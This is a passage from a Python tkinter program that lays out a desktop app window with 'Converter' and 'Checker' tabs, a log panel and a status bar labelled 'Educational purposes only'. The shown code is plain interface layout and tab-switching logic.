                 font=("segoe ui", 9), pady=10).pack(side="left")

        tk.Label(navbar,
                 text="github.com/matheeshapathirana",
                 bg=BG2, fg=MUTED, font=("segoe ui", 8),
                 pady=10, padx=20).pack(side="right")

        # ── Tab bar (custom)
        tabbar = tk.Frame(self, bg=BG)
        tabbar.pack(fill="x", padx=0, pady=0)

        self._tab_btns  = {}
        self._tab_pages = {}

        for name in ("Converter", "Checker"):
            btn = tk.Button(
                tabbar, text=name,
                bg=BG, fg=TEXT_DIM,
                activebackground=CARD, activeforeground=WHITE,
                relief="flat", cursor="hand2",
                font=("segoe ui", 9, "bold"),
                padx=20, pady=10, bd=0,
                command=lambda n=name: self._switch(n)
            )
            btn.pack(side="left")
            self._tab_btns[name] = btn

        # Active tab indicator line
        self._tab_line = tk.Frame(self, bg=RED, height=2)
        self._tab_line.place(x=0, y=0)  # will be positioned by _switch

        # ── Content area + log
        content_area = tk.Frame(self, bg=BG)
        content_area.pack(fill="both", expand=True)

        # Log panel on the right
        log_panel = LogPanel(content_area)
        log_panel.pack(side="right", fill="y", padx=(2, 0))
        log_panel.config(width=340)
        self.log = log_panel

        # Page container
        self._container = tk.Frame(content_area, bg=CARD)
        self._container.pack(side="left", fill="both", expand=True)

        # Build pages
        self._tab_pages["Converter"] = ConverterTab(self._container, self.log)
        self._tab_pages["Checker"]   = CheckerTab(self._container, self.log)

        # ── Status bar
        statusbar = tk.Frame(self, bg=BG3, height=24)
        statusbar.pack(fill="x", side="bottom")
        tk.Label(statusbar, text="●  Educational purposes only",
                 bg=BG3, fg=RED, font=("segoe ui", 7),
                 pady=4, padx=10).pack(side="left")
        tk.Label(statusbar, text="by Matheesha Pathirana",
                 bg=BG3, fg=MUTED, font=("segoe ui", 7),
                 pady=4, padx=10).pack(side="right")

        self._switch("Checker")
        self.log.log("Application started.", "info")

    def _switch(self, name):
        for page in self._tab_pages.values():
            page.pack_forget()
        self._tab_pages[name].pack(fill="both", expand=True)

        for n, btn in self._tab_btns.items():
            if n == name:
                btn.config(fg=WHITE, bg=CARD)
            else:
                btn.config(fg=TEXT_DIM, bg=BG)


if __name__ == "__main__":
    app = App()
    app.mainloop()
